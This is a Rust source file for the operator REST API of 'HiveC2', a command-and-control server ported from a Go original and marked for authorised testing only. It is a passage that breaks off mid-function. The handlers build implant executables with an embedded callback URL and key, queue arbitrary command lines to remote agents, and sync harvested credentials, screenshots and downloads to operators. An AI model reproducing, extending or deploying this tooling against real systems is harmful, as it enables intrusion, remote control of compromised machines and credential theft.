// handlers.rs — HiveC2 operator REST API. Endpoint list + request/response
// formats match connector.go / tc_*.go of the original Go server.
// FOR AUTHORIZED TESTING ONLY.

use crate::auth::{hex_sha256, make_token, username_from_headers, Claims};
use crate::state::*;
use axum::{
    body::Body,
    extract::{Query, State, WebSocketUpgrade},
    http::{header, HeaderMap, StatusCode},
    response::{IntoResponse, Response},
    Json,
};
use base64::{engine::general_purpose::STANDARD as B64, Engine};
use chrono::Utc;
use jsonwebtoken::{decode, Algorithm, DecodingKey, Validation};
use serde::Deserialize;
use serde_json::{json, Value};
use std::collections::{HashMap, HashSet};
use uuid::Uuid;

fn ok(v: Value) -> Response { (StatusCode::OK, Json(v)).into_response() }
fn ok_msg(msg: &str) -> Response { ok(json!({"message": msg, "ok": true})) }
fn err(status: StatusCode, msg: &str) -> Response { (status, Json(json!({"message":msg,"ok":false}))).into_response() }
fn err200(msg: &str) -> Response { ok(json!({"message": msg, "ok": false})) }

// ===================== AUTH =====================

#[derive(Debug, Deserialize)]
pub struct CredentialsReq { pub username: String, pub password: String, pub version: Option<String> }

pub async fn login(State(st): State<SharedState>, Json(creds): Json<CredentialsReq>) -> Response {
    let version = creds.version.unwrap_or_else(|| "1.1".into());
    let now = std::time::Instant::now();
    let (max_attempts, lockout) = {
        let s = st.read().await;
        if let Some((fails, until)) = s.login_failures.get(&creds.username) {
            if s.max_login_attempts > 0 && *fails >= s.max_login_attempts && now < *until {
                return err(StatusCode::TOO_MANY_REQUESTS, "too many failed logins; account temporarily locked");
            }
        }
        (s.max_login_attempts, s.lockout_seconds)
    };
    // Original: recvHash = SHA256(password-from-client); compare to stored SHA256.
    // We also accept a pre-hashed hex password for compatibility.
    let hash = hex_sha256(&creds.password);
    let state = st.read().await;
    let valid = state.operators.get(&creds.username)
        .map(|op| op.password == hash || op.password == creds.password)
        .unwrap_or(false);
    drop(state);
    if !valid {
        if max_attempts > 0 {
            let mut s = st.write().await;
            let entry = s
                .login_failures
                .entry(creds.username.clone())
                .or_insert((0, now));
            if now >= entry.1 {
                entry.0 = 0;
            }
            entry.0 += 1;
            entry.1 = now + std::time::Duration::from_secs(lockout);
        }
        return err(StatusCode::UNAUTHORIZED, "incorrect password");
    }
    {
        let mut s = st.write().await;
        s.login_failures.remove(&creds.username);
    }
    let (akey, rkey, ah, rh) = {
        let s = st.read().await;
        (s.access_key.clone(), s.refresh_key.clone(), s.access_hours, s.refresh_hours)
    };
    let access = make_token(&akey, &creds.username, &version, ah);
    let refresh = make_token(&rkey, &creds.username, &version, rh);
    ok(json!({"access_token":access,"refresh_token":refresh}))
}

/// Current operator identity (protected).
pub async fn me(State(st): State<SharedState>, headers: HeaderMap) -> Response {
    match username_from_headers(&st, &headers).await {
        Some(user) => {
            let endpoint = { st.read().await.endpoint.clone() };
            ok(json!({"username": user, "endpoint": endpoint, "ok": true}))
        }
        None => err(StatusCode::UNAUTHORIZED, "authorization token required"),
    }
}

/// Original reads the refresh token from `Authorization: Bearer` header./// We accept header first, JSON body {"refresh_token": ...} as fallback.
pub async fn refresh(State(st): State<SharedState>, headers: HeaderMap, body: Option<Json<Value>>) -> Response {
    let tok = headers.get(header::AUTHORIZATION)
        .and_then(|v| v.to_str().ok())
        .and_then(|s| s.strip_prefix("Bearer "))
        .map(|s| s.to_string())
        .or_else(|| body.and_then(|Json(b)| b.get("refresh_token").and_then(|v| v.as_str()).map(|s| s.to_string())))
        .unwrap_or_default();
    if tok.is_empty() { return err(StatusCode::UNAUTHORIZED, "refresh token required"); }
    let (rkey, akey, ah) = {
        let s = st.read().await;
        (s.refresh_key.clone(), s.access_key.clone(), s.access_hours)
    };
    let claims = decode::<Claims>(&tok, &DecodingKey::from_secret(&rkey), &Validation::new(Algorithm::HS256))
        .ok().map(|d| d.claims);
    let claims = match claims { Some(c) => c, None => return err(StatusCode::UNAUTHORIZED, "invalid refresh token") };
    let access = make_token(&akey, &claims.username, &claims.version, ah);
    ok(json!({"access_token":access}))
}

// ===================== SYNC / SUBSCRIBE =====================

pub async fn sync(State(st): State<SharedState>, headers: HeaderMap) -> Response {
    let user = match username_from_headers(&st, &headers).await {
        Some(u) => u,
        None => return err200("Server error: username not found in context"),
    };
    // Trigger sync in background: gather presync packets and push to client WS.
    let st2 = st.clone();
    tokio::spawn(async move {
        let cats: Vec<String> = {
            let s = st2.read().await;
            match s.clients.get(&user) {
                Some(c) if !c.synced => c.subscriptions.iter().cloned().collect(),
                _ => return,
            }
        };
        send_sync_categories(&st2, &user, &cats).await;
        let mut s = st2.write().await;
        if let Some(c) = s.clients.get_mut(&user) { c.synced = true; }
    });
    ok_msg("sync started")
}

#[derive(Debug, Deserialize)]
pub struct SubscribeReq { pub categories: Vec<String>, #[serde(default)] pub console_team_mode: Option<bool> }

pub async fn subscribe(State(st): State<SharedState>, headers: HeaderMap, Json(body): Json<SubscribeReq>) -> Response {
    let user = match username_from_headers(&st, &headers).await {
        Some(u) => u,
        None => return err200("Server error: username not found in context"),
    };
    if body.categories.is_empty() {
        return err(StatusCode::BAD_REQUEST, "No categories specified");
    }
    let mut new_cats = Vec::new();
    {
        let mut s = st.write().await;
        let client = match s.clients.get_mut(&user) {
            Some(c) => c,
            None => return ok_msg("subscribe started"), // client not connected via WS yet
        };
        if let Some(ctm) = body.console_team_mode { client.console_team_mode = ctm; }
        let mut seen = HashSet::new();
        for raw in &body.categories {
            let cat = raw.trim();
            if cat.is_empty() || !seen.insert(cat.to_string()) { continue; }
            if !client.is_subscribed(cat) {
                client.subscribe(cat);
                // realtime-only categories don't need presync
                match cat {
                    SYNC_TASKS_MANAGER | SYNC_TASKS_ONLY_JOBS | SYNC_CHAT_REALTIME
                    | SYNC_DOWNLOADS_REALTIME | SYNC_SCREENSHOT_REALTIME
                    | SYNC_CREDENTIALS_REALTIME | SYNC_TARGETS_REALTIME => {}
                    _ => new_cats.push(cat.to_string()),
                }
            }
        }
    }
    if !new_cats.is_empty() {
        send_sync_categories(&st, &user, &new_cats).await;
    }
    ok_msg("subscribe started")
}

// ===================== OTP =====================

#[derive(Debug, Deserialize)]
pub struct AccessOtp {
    #[serde(rename = "type")] pub otp_type: String,
    #[serde(default)] pub data: Option<Value>,
}

/// POST /otp/generate — mirrors tcOTP_Generate.
/// Body: {"type": "connect|channel_*|download|tmp_upload", "data": {...}}
/// Response: {"message": "<otp>", "ok": true}
pub async fn otp_generate(State(st): State<SharedState>, headers: HeaderMap, Json(q): Json<AccessOtp>) -> Response {
    let user = match username_from_headers(&st, &headers).await {
        Some(u) => u,
        None => return err200("username not found in context"),
    };
    let version = {
        let s = st.read().await;
        s.clients.get(&user).map(|c| c.version.clone()).unwrap_or_else(|| "1.1".into())
    };
    let data = match q.data {
        Some(d) => d,
        None => return err(StatusCode::BAD_REQUEST, "data is required"),
    };

    let payload = match q.otp_type.as_str() {
        "connect" => {
            let mut cd: ConnectOtpData = serde_json::from_value(data.clone())
                .unwrap_or_else(|_| ConnectOtpData {
                    username: String::new(), version: String::new(),
                    client_type: 0, console_team_mode: false, subscriptions: vec![],
                });
            cd.username = user.clone();
            cd.version = version.clone();
            if cd.client_type == 0 { cd.client_type = 3; } // CLI default; UI sends 1
            OtpPayload::Connect(cd)
        }
        "channel_tunnel" | "channel_terminal" | "channel_agent_build" => {
            OtpPayload::Channel(ChannelOtpData { username: user.clone(), channel_data: data })
        }
        "download" => {
            let id = data.get("id").and_then(|v| v.as_str()).unwrap_or("").to_string();
            if id.is_empty() { return err(StatusCode::BAD_REQUEST, "invalid file data"); }
            let exists = st.read().await.downloads.contains_key(&id);
            if !exists { return err200("Invalid FileId"); }
            OtpPayload::FileId(id)
        }
        "tmp_upload" => {
            let id = data.get("id").and_then(|v| v.as_str()).unwrap_or("").to_string();
            if id.is_empty() { return err(StatusCode::BAD_REQUEST, "invalid file data"); }
            OtpPayload::FileId(id)
        }
        _ => return err(StatusCode::BAD_REQUEST, "unknown OTP type"),
    };

    // 32-byte hex token, like utils/token/otp.go
    let token = {
        use rand::RngCore;
        let mut b = [0u8; 32];
        rand::thread_rng().fill_bytes(&mut b);
        b.iter().map(|x| format!("{:02x}", x)).collect::<String>()
    };
    let mut s = st.write().await;
    s.otps.insert(token.clone(), OtpEntry {
        otp_type: q.otp_type.clone(),
        payload,
        expires: Utc::now() + chrono::Duration::seconds(120),
    });
    drop(s);
    let _ = st.read().await.events.send(json!({"type":"otp","otp":token,"username":user}).to_string());
    ok(json!({"message": token, "ok": true}))
}

/// Consume an OTP (one-time use, like OTPManager.Validate).
async fn consume_otp(st: &SharedState, token: &str) -> Option<(String, OtpPayload)> {
    let mut s = st.write().await;
    let entry = s.otps.remove(token)?;
    if entry.expires < Utc::now() { return None; }
    Some((entry.otp_type, entry.payload))
}

/// GET /otp/validate?otp= — public check (used by clients to test OTP).
pub async fn otp_validate(State(st): State<SharedState>, Query(q): Query<HashMap<String,String>>) -> Response {
    let otp = q.get("otp").map(|s| s.as_str()).unwrap_or("");
    let s = st.read().await;
    match s.otps.get(otp) {
        Some(e) if e.expires >= Utc::now() => ok(json!({"otp_type": e.otp_type, "ok": true})),
        _ => err(StatusCode::UNAUTHORIZED, "invalid otp"),
    }
}

// ===================== OTP WebSocket: /connect =====================

/// GET /connect?otp= — operator event channel (replaces JWT /connect).
pub async fn ws_connect(State(st): State<SharedState>, ws: WebSocketUpgrade, Query(q): Query<HashMap<String,String>>) -> Response {
    let otp = q.get("otp").cloned().unwrap_or_default();
    let st2 = st.clone();
    ws.on_upgrade(move |socket| async move {
        let (otp_type, payload) = match consume_otp(&st2, &otp).await {
            Some(x) => x,
            None => return, // invalid/expired OTP — just close
        };
        if otp_type != "connect" { return; }
        let data = match payload { OtpPayload::Connect(d) => d, _ => return };

        // Register client (one WS per username, like TsClientExists check)
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel::<String>();
        {
            let mut s = st2.write().await;
            if s.clients.contains_key(&data.username) { return; } // already connected
            let mut subs = HashSet::new();
            for c in &data.subscriptions { subs.insert(c.clone()); }
            // initial sync categories always subscribed
            for c in [SYNC_EXTENDERS, SYNC_SCRIPTS, SYNC_LISTENERS, SYNC_AGENTS, SYNC_PIVOTS] {
                subs.insert(c.to_string());
            }
            s.clients.insert(data.username.clone(), ClientConn {
                username: data.username.clone(),
                version: data.version.clone(),
                client_type: data.client_type,
                console_team_mode: data.console_team_mode,
                subscriptions: subs,
                synced: false,
                tx,
            });
        }
        let _ = st2.read().await.events.send(json!({"type":"client","action":"connect","username":data.username}).to_string());

        // Split socket: writer forwards queued packets, reader drains inbound.
        let (mut sink, mut stream) = socket.split();
        use futures::{SinkExt, StreamExt};
        let writer = tokio::spawn(async move {
            while let Some(msg) = rx.recv().await {
                if sink.send(axum::extract::ws::Message::Text(msg)).await.is_err() { break; }
            }
        });
        // Initial sync for subscribed categories
        let cats: Vec<String> = {
            let s = st2.read().await;
            s.clients.get(&data.username).map(|c| c.subscriptions.iter().cloned().collect()).unwrap_or_default()
        };
        send_sync_categories(&st2, &data.username, &cats).await;
        {
            let mut s = st2.write().await;
            if let Some(c) = s.clients.get_mut(&data.username) { c.synced = true; }
        }

        // Reader loop: respond to pings, ignore other messages (original does the same)
        while let Some(msg) = stream.next().await {
            match msg {
                Ok(axum::extract::ws::Message::Close(_)) | Err(_) => break,
                Ok(_) => {}
            }
        }
        // Disconnect
        {
            let mut s = st2.write().await;
            s.clients.remove(&data.username);
        }
        let _ = st2.read().await.events.send(json!({"type":"client","action":"disconnect","username":data.username}).to_string());
        writer.abort();
    })
}

/// GET /channel?otp= — tunnel/terminal/build data channel.
pub async fn ws_channel(State(st): State<SharedState>, ws: WebSocketUpgrade, Query(q): Query<HashMap<String,String>>) -> Response {
    let otp = q.get("otp").cloned().unwrap_or_default();
    let st2 = st.clone();
    ws.on_upgrade(move |socket| async move {
        let (otp_type, payload) = match consume_otp(&st2, &otp).await {
            Some(x) => x,
            None => return,
        };
        if !otp_type.starts_with("channel_") { return; }
        let data = match payload { OtpPayload::Channel(d) => d, _ => return };
        {
            let s = st2.read().await;
            if !s.clients.contains_key(&data.username) { return; } // client not connected
        }
        let channel_data = data.channel_data.to_string();
        // No real agent channels in this reimplementation: acknowledge and echo
        // a status packet, then bridge inbound messages to the event bus.
        let (mut sink, mut stream) = socket.split();
        use futures::{SinkExt, StreamExt};
        let _ = sink.send(axum::extract::ws::Message::Text(json!({
            "type":"channel_open","channel":otp_type,"data":channel_data
        }).to_string())).await;
        while let Some(msg) = stream.next().await {
            match msg {
                Ok(axum::extract::ws::Message::Text(t)) => {
                    let _ = st2.read().await.events.send(json!({
                        "type":"channel_data","channel":otp_type,"username":data.username,"data":t
                    }).to_string());
                }
                Ok(axum::extract::ws::Message::Close(_)) | Err(_) => break,
                Ok(_) => {}
            }
        }
    })
}

// ===================== OTP file endpoints =====================

/// POST /otp/upload/temp?otp=&filename= — file upload for agent commands.
/// Accepts raw body (the original uses multipart; we also accept multipart-ish
/// bodies by storing the whole payload — clients should send raw bytes).
pub async fn otp_upload_temp(State(st): State<SharedState>, Query(q): Query<HashMap<String,String>>, body: Body) -> Response {
    let otp = q.get("otp").map(|s| s.as_str()).unwrap_or("");
    let (otp_type, payload) = match consume_otp(&st, otp).await {
        Some(x) => x,
        None => return err(StatusCode::UNAUTHORIZED, "invalid or expired OTP"),
    };
    if otp_type != "tmp_upload" { return err(StatusCode::FORBIDDEN, "invalid OTP type"); }
    let file_id = match payload { OtpPayload::FileId(id) => id, _ => return err(StatusCode::FORBIDDEN, "invalid OTP data") };

    let filename = q.get("filename").map(|s| s.as_str()).unwrap_or("upload.bin").to_string();
    let bytes = match axum::body::to_bytes(body, 2 << 30).await {
        Ok(b) => b,
        Err(_) => return err(StatusCode::BAD_REQUEST, "failed to read body"),
    };
    let mut s = st.write().await;
    s.files.insert(file_id.clone(), bytes.to_vec());
    s.file_names.insert(file_id, filename);
    ok(json!({"ok": true}))
}

/// GET /otp/download/sync?otp= — download agent file by OTP.
pub async fn otp_download_sync(State(st): State<SharedState>, Query(q): Query<HashMap<String,String>>) -> Response {
    let otp = q.get("otp").map(|s| s.as_str()).unwrap_or("");
    let (otp_type, payload) = match consume_otp(&st, otp).await {
        Some(x) => x,
        None => return err(StatusCode::UNAUTHORIZED, "invalid or expired OTP"),
    };
    if otp_type != "download" { return err(StatusCode::FORBIDDEN, "invalid OTP type"); }
    let file_id = match payload { OtpPayload::FileId(id) => id, _ => return err(StatusCode::FORBIDDEN, "invalid OTP data") };
    let s = st.read().await;
    match s.files.get(&file_id) {
        Some(bytes) => {
            let name = s.file_names.get(&file_id).cloned().unwrap_or_else(|| file_id.clone());
            Response::builder()
                .status(StatusCode::OK)
                .header(header::CONTENT_TYPE, "application/octet-stream")
                .header(header::CONTENT_DISPOSITION, format!("attachment; filename=\"{}\"", name))
                .header(header::CONTENT_LENGTH, bytes.len().to_string())
                .body(Body::from(bytes.clone()))
                .unwrap_or_else(|_| err(StatusCode::INTERNAL_SERVER_ERROR, "build response"))
        }
        None => err(StatusCode::NOT_FOUND, "File not found"),
    }
}

// ===================== SYNC engine =====================

/// Build presync packets for the requested categories and push them to the
/// client's WS queue as JSON sync messages (our JSON variant of SpSync* packets).
async fn send_sync_categories(st: &SharedState, username: &str, categories: &[String]) {
    let requested: HashSet<&str> = categories.iter().map(|s| s.as_str()).collect();
    let mut batches: Vec<(String, Vec<Value>)> = Vec::new();

    {
        let s = st.read().await;
        let has = |c: &str| requested.contains(c);

        if has(SYNC_EXTENDERS) {
            let mut pkts = Vec::new();
            for l in s.listeners.values() {
                pkts.push(json!({"type":"listener_reg","name":l.name,"protocol":l.protocol,"kind":l.listener_type}));
            }
            for a in s.agents.values() {
                pkts.push(json!({"type":"agent_reg","name":a.agent_type,"agent":a.name}));
            }
            batches.push((SYNC_EXTENDERS.into(), pkts));
        }
        if has(SYNC_SCRIPTS) {
            batches.push((SYNC_SCRIPTS.into(), vec![]));
        }
        if has(SYNC_LISTENERS) {
            let mut pkts: Vec<Value> = s.listeners.values()
                .map(|l| serde_json::to_value(l).unwrap_or(json!({}))).collect();
            pkts.sort_by(|a, b| a.get("id").and_then(|v| v.as_str()).cmp(&b.get("id").and_then(|v| v.as_str())));
            batches.push((SYNC_LISTENERS.into(), pkts));
        }
        if has(SYNC_AGENTS) || has(SYNC_AGENTS_ONLY_ACTIVE) {
            let only_active = has(SYNC_AGENTS_ONLY_ACTIVE) && !has(SYNC_AGENTS);
            let mut pkts: Vec<Value> = s.agents.values()
                .filter(|a| !only_active || !is_inactive(&a.mark))
                .map(|a| serde_json::to_value(a).unwrap_or(json!({}))).collect();
            pkts.sort_by(|a, b| a.get("id").and_then(|v| v.as_str()).cmp(&b.get("id").and_then(|v| v.as_str())));
            batches.push((SYNC_AGENTS.into(), pkts));
        }
        if has(SYNC_AGENTS_INACTIVE) {
            let pkts: Vec<Value> = s.agents.values()
                .filter(|a| is_inactive(&a.mark))
                .map(|a| serde_json::to_value(a).unwrap_or(json!({}))).collect();
            batches.push((SYNC_AGENTS_INACTIVE.into(), pkts));
        }
        if has(SYNC_PIVOTS) {
            batches.push((SYNC_PIVOTS.into(), vec![]));
        }
        if has(SYNC_TASKS_HISTORY) {
            let only_jobs = requested.contains(SYNC_TASKS_ONLY_JOBS);
            let mut pkts: Vec<Value> = s.tasks.values()
                .filter(|t| !only_jobs || t.extra.get("kind").and_then(|v| v.as_str()) == Some("job"))
                .map(|t| serde_json::to_value(t).unwrap_or(json!({}))).collect();
            pkts.sort_by(|a, b| a.get("created").and_then(|v| v.as_str()).cmp(&b.get("created").and_then(|v| v.as_str())));
            batches.push((SYNC_TASKS_HISTORY.into(), pkts));
        }
        if has(SYNC_CONSOLE_HISTORY) {
            let pkts: Vec<Value> = s.tasks.values()
                .filter(|t| !t.result.is_empty())
                .map(|t| json!({"agent_id":t.agent_id,"task_id":t.id,"message":t.result,"client":t.extra.get("client").and_then(|v|v.as_str()).unwrap_or("")}))
                .collect();
            batches.push((SYNC_CONSOLE_HISTORY.into(), pkts));
        }
        if has(SYNC_CHAT_HISTORY) {
            let pkts: Vec<Value> = s.chat.iter()
                .map(|m| json!({"from":m.from,"message":m.message,"time":m.time})).collect();
            batches.push((SYNC_CHAT_HISTORY.into(), pkts));
        }
        if has(SYNC_DOWNLOADS_HISTORY) {
            let pkts: Vec<Value> = s.downloads.values()
                .map(|d| serde_json::to_value(d).unwrap_or(json!({}))).collect();
            batches.push((SYNC_DOWNLOADS_HISTORY.into(), pkts));
        }
        if has(SYNC_SCREENSHOT_HISTORY) {
            let pkts: Vec<Value> = s.screenshots.values()
                .map(|x| serde_json::to_value(x).unwrap_or(json!({}))).collect();
            batches.push((SYNC_SCREENSHOT_HISTORY.into(), pkts));
        }
        if has(SYNC_CREDENTIALS_HISTORY) {
            let pkts: Vec<Value> = s.creds.values()
                .map(|c| serde_json::to_value(c).unwrap_or(json!({}))).collect();
            batches.push((SYNC_CREDENTIALS_HISTORY.into(), vec![json!({"creds":pkts})]));
        }
        if has(SYNC_TARGETS_HISTORY) {
            let pkts: Vec<Value> = s.targets.values()
                .map(|t| serde_json::to_value(t).unwrap_or(json!({}))).collect();
            batches.push((SYNC_TARGETS_HISTORY.into(), vec![json!({"targets":pkts})]));
        }
        if has(SYNC_TUNNELS) {
            let pkts: Vec<Value> = s.tunnels.values()
                .map(|t| serde_json::to_value(t).unwrap_or(json!({}))).collect();
            batches.push((SYNC_TUNNELS.into(), pkts));
        }
        if has(SYNC_NOTIFICATIONS) {
            batches.push((SYNC_NOTIFICATIONS.into(), vec![]));
        }
    }

    // Push: sync_start → per-category batches → sync_finish
    let total: usize = batches.iter().map(|(_, p)| p.len()).sum();
    let client_tx = {
        let s = st.read().await;
        s.clients.get(username).map(|c| c.tx.clone())
    };
    let tx = match client_tx { Some(t) => t, None => return };
    let _ = tx.send(json!({"type":"sync_start","total":total}).to_string());
    for (cat, pkts) in batches {
        // chunk into batches of 500 like the original
        for chunk in pkts.chunks(500) {
            let _ = tx.send(json!({"type":"sync_category","category":cat,"packets":chunk}).to_string());
        }
    }
    let _ = tx.send(json!({"type":"sync_finish"}).to_string());
}

fn is_inactive(mark: &str) -> bool {
    mark == "Inactive" || mark == "Terminated" || mark == "Disconnect"
}

// ===================== LISTENERS =====================
// Original body: {"name","type","config"} for create/edit/stop/pause/resume.

#[derive(Debug, Deserialize)]
pub struct ListenerReq { pub name: String, #[serde(rename="type")] pub kind: String, #[serde(default)] pub config: String }

pub async fn listener_list(State(st): State<SharedState>) -> Response {
    let s = st.read().await;
    let list: Vec<&Listener> = s.listeners.values().collect();
    ok(json!(list))
}

fn valid_listener_name(name: &str) -> bool {
    !name.is_empty() && name.len() <= 64 && name.chars().all(|c| c.is_alphanumeric() || c == '_' || c == '-')
}

pub async fn listener_create(State(st): State<SharedState>, Json(b): Json<ListenerReq>) -> Response {
    if !valid_listener_name(&b.name) { return err200("Invalid listener name"); }
    let id = Uuid::new_v4().to_string();
    let l = Listener {
        id: id.clone(), name: b.name.clone(), listener_type: b.kind.clone(),
        protocol: b.kind.clone(), host: "0.0.0.0".into(), port: 0,
        status: "running".into(), extra: json!({"config": b.config}),
    };
    st.write().await.listeners.insert(id.clone(), l);
    // Bind the real socket now: a listener that cannot bind is not created.
    match crate::listeners::start_listener(st.clone(), &id).await {
        Ok(port) => {
            let _ = st.read().await.events.send(json!({"type":"listener","action":"create","id":id,"name":b.name}).to_string());
            ok(json!({"message": format!("Listener started on port {}", port), "ok": true}))
        }
        Err(e) => {
            st.write().await.listeners.remove(&id);
            err200(&format!("Listener error: {}", e))
        }
    }
}

pub async fn listener_edit(State(st): State<SharedState>, Json(b): Json<ListenerReq>) -> Response {
    let (id, was_running) = {
        let mut s = st.write().await;
        let (id, status) = match s.listeners.values_mut().find(|l| l.name == b.name) {
            Some(l) => {
                l.listener_type = b.kind.clone();
                l.protocol = b.kind.clone();
                l.extra = json!({"config": b.config, "agent_key": l.extra.get("agent_key").cloned().unwrap_or(json!(""))});
                (l.id.clone(), l.status.clone())
            }
            None => return err200("listener not found"),
        };
        (id, status == "running")
    };
    if was_running {
        // Rebind with the new config.
        crate::listeners::stop_listener(&st, &id).await;
        if let Err(e) = crate::listeners::start_listener(st.clone(), &id).await {
            return err200(&format!("Listener error: {}", e));
        }
    }
    ok_msg("Listener Edited")
}

async fn listener_status(st: &SharedState, name: &str, status: &str, msg: &str) -> Response {
    let id = {
        let mut s = st.write().await;
        match s.listeners.values_mut().find(|l| l.name == name) {
            Some(l) => {
                l.status = status.into();
                l.id.clone()
            }
            None => return err200("listener not found"),
        }
    };
    match status {
        "stopped" => crate::listeners::stop_listener(st, &id).await,
        "paused" => {
            crate::listeners::set_paused(st, &id, true).await;
        }
        "running" => {
            crate::listeners::set_paused(st, &id, false).await;
        }
        _ => {}
    }
    ok_msg(msg)
}
pub async fn listener_stop(State(st): State<SharedState>, Json(b): Json<ListenerReq>) -> Response {
    listener_status(&st, &b.name, "stopped", "Listener stopped").await
}
pub async fn listener_pause(State(st): State<SharedState>, Json(b): Json<ListenerReq>) -> Response {
    listener_status(&st, &b.name, "paused", "Listener paused").await
}
pub async fn listener_resume(State(st): State<SharedState>, Json(b): Json<ListenerReq>) -> Response {
    listener_status(&st, &b.name, "running", "Listener resumed").await
}

// ===================== AGENTS =====================
// Original bodies use agent_id_array / id / cmdline / data / ax_hook_id etc.

pub async fn agent_list(State(st): State<SharedState>) -> Response {
    let s = st.read().await;
    let list: Vec<&Agent> = s.agents.values().collect();
    ok(json!(list))
}

/// Locate the compiled agent binary: env override, then next to the server
/// executable, then the working directory.
fn find_agent_exe() -> Option<std::path::PathBuf> {
    if let Ok(p) = std::env::var("HIVEC2_AGENT_EXE") {
        let p = std::path::PathBuf::from(p);
        if p.exists() { return Some(p); }
    }
    if let Ok(exe) = std::env::current_exe() {
        if let Some(dir) = exe.parent() {
            for c in ["hivec2-agent.exe", "agent.exe"] {
                let p = dir.join(c);
                if p.exists() { return Some(p); }
            }
        }
    }
    if let Ok(cwd) = std::env::current_dir() {
        let p = cwd.join("hivec2-agent.exe");
        if p.exists() { return Some(p); }
    }
    None
}

/// POST /agent/generate — returns base64("filename:content") with a real
/// agent executable. The listener URL/key are appended as a config trailer
/// that the agent reads from its own file at startup.
#[derive(Debug, Deserialize)]
pub struct AgentGenerateReq {
    pub agent: String,
    #[serde(default)] pub listener_name: Vec<String>,
    #[serde(default)] pub config: String,
}
pub async fn agent_generate(State(st): State<SharedState>, Json(b): Json<AgentGenerateReq>) -> Response {
    if b.agent.is_empty() { return err200("invalid agent config"); }
    let (name, url, key) = {
        let s = st.read().await;
        let mut chosen = None;
        for ln in &b.listener_name {
            if let Some(l) = s.listeners.values().find(|l| &l.name == ln) {
                chosen = Some(l);
                break;
            }
        }
        if chosen.is_none() {
            chosen = s.listeners.values().find(|l| l.status == "running");
        }
        let l = match chosen {
            Some(l) => l,
            None => return err200("no listener available to generate the agent for"),
        };
        let cfg = l.extra.get("config").and_then(|c| c.as_str()).unwrap_or("");
        let host = crate::listeners::agent_host(cfg, &l.host);
        let key = l.extra.get("agent_key").and_then(|k| k.as_str()).unwrap_or("").to_string();
        if key.is_empty() || l.port == 0 {
            return err200("listener is not running");
        }
        (l.name.clone(), format!("http://{}:{}", host, l.port), key)
    };
    let exe = match find_agent_exe() {
        Some(p) => p,
        None => return err200("agent executable not found (build hivec2-agent or set HIVEC2_AGENT_EXE)"),
    };
    let mut data = match std::fs::read(&exe) {
        Ok(d) => d,
        Err(e) => return err200(&format!("cannot read agent executable: {}", e)),
    };
    let cfg = json!({
        "url": url, "key": key, "listener": name,
        "sleep": 2, "jitter": 10, "name": b.agent,
        "extra": b.config,
    });
    let cfg_bytes = match serde_json::to_vec(&cfg) {
        Ok(v) => v,
        Err(e) => return err200(&format!("config error: {}", e)),
    };
    // Trailer format: "HVC2CFG1" + u64 LE length + JSON config.
    data.extend_from_slice(b"HVC2CFG1");
    data.extend_from_slice(&(cfg_bytes.len() as u64).to_le_bytes());
    data.extend_from_slice(&cfg_bytes);
    let encoded = format!(
        "{}:{}",
        B64.encode(format!("{}.exe", b.agent)),
        B64.encode(&data)
    );
    ok(json!({"message": encoded, "ok": true}))
}

#[derive(Debug, Deserialize)]
pub struct AgentIdArray { #[serde(default, alias="agent_id_array", alias="id_array")] pub ids: Vec<String> }

pub async fn agent_remove(State(st): State<SharedState>, Json(b): Json<AgentIdArray>) -> Response {
    let mut s = st.write().await;
    let mut errors = Vec::new();
    for id in &b.ids {
        if s.agents.remove(id).is_none() { errors.push(format!("agent {} not found", id)); }
    }
    if errors.is_empty() { ok_msg("") } else { err200(&errors.join("\n")) }
}

pub async fn agent_console_remove(State(st): State<SharedState>, Json(b): Json<AgentIdArray>) -> Response {
    let mut s = st.write().await;
    for id in &b.ids {
        s.tasks.retain(|_, t| t.agent_id != *id);
    }
    ok_msg("")
}

/// POST /agent/command/execute — original CommandData:
/// {"id","ui","cmdline","data","ax_hook_id","ax_handler_id","wait_answer"}
#[derive(Debug, Deserialize)]
pub struct CommandExecute {
    #[serde(default, alias="agent_id")] pub id: String,
    #[serde(default)] pub ui: bool,
    #[serde(default)] pub cmdline: String,
    #[serde(default)] pub data: String,
    #[serde(default)] pub ax_hook_id: String,
    #[serde(default)] pub ax_handler_id: String,
    #[serde(default)] pub wait_answer: bool,
}

async fn dispatch_command(st: &SharedState, user: &str, cmd: &CommandExecute) -> Response {
    if cmd.id.is_empty() || cmd.cmdline.is_empty() {
        return err200("id and cmdline are required");
    }
    let agent_exists = st.read().await.agents.contains_key(&cmd.id);
    if !agent_exists { return err200(&format!("agent not found: {}", cmd.id)); }
    let task_id = Uuid::new_v4().to_string();
    let mut extra = json!({"kind":"execute","client":user,"ui":cmd.ui,
        "ax_hook_id":cmd.ax_hook_id,"ax_handler_id":cmd.ax_handler_id});
    if !cmd.data.is_empty() {
        if let Ok(v) = serde_json::from_str::<Value>(&cmd.data) { extra["args"] = v; }
    }
    let task = Task {
        id: task_id.clone(), agent_id: cmd.id.clone(), command: cmd.cmdline.clone(),
        status: "tasked".into(), result: String::new(), created: Utc::now(), extra,
    };
    let mut s = st.write().await;
    s.tasks.insert(task_id.clone(), task);
    let _ = s.events.send(json!({"type":"task","action":"create","id":task_id,"agent_id":cmd.id}).to_string());
    ok_msg("")
}

pub async fn agent_command_execute(State(st): State<SharedState>, headers: HeaderMap, Json(b): Json<CommandExecute>) -> Response {
    let user = username_from_headers(&st, &headers).await.unwrap_or_else(|| "unknown".into());
    dispatch_command(&st, &user, &b).await
}

/// POST /agent/command/file — original body {"object_id"} referencing an
/// uploaded temp file that contains the CommandData JSON.
#[derive(Debug, Deserialize)]
pub struct CommandFile { pub object_id: String }
pub async fn agent_command_file(State(st): State<SharedState>, headers: HeaderMap, Json(b): Json<CommandFile>) -> Response {
    let user = username_from_headers(&st, &headers).await.unwrap_or_else(|| "unknown".into());
    let content = {
        let s = st.read().await;
        match s.files.get(&b.object_id) { Some(c) => c.clone(), None => return err200("file not found") }
    };
    let cmd: CommandExecute = match serde_json::from_slice(&content) {
        Ok(c) => c,
        Err(e) => return err200(&format!("invalid command file: {}", e)),
    };
    dispatch_command(&st, &user, &cmd).await
}

/// POST /agent/command/raw — {"id","cmdline"} raw command line.
#[derive(Debug, Deserialize)]
pub struct CommandRaw { #[serde(default, alias="agent_id")] pub id: String, #[serde(default)] pub cmdline: String }
pub async fn agent_command_raw(State(st): State<SharedState>, headers: HeaderMap, Json(b): Json<CommandRaw>) -> Response {
    let user = username_from_headers(&st, &headers).await.unwrap_or_else(|| "unknown".into());
    let cmd = CommandExecute { id: b.id, ui: false, cmdline: b.cmdline, data: String::new(),
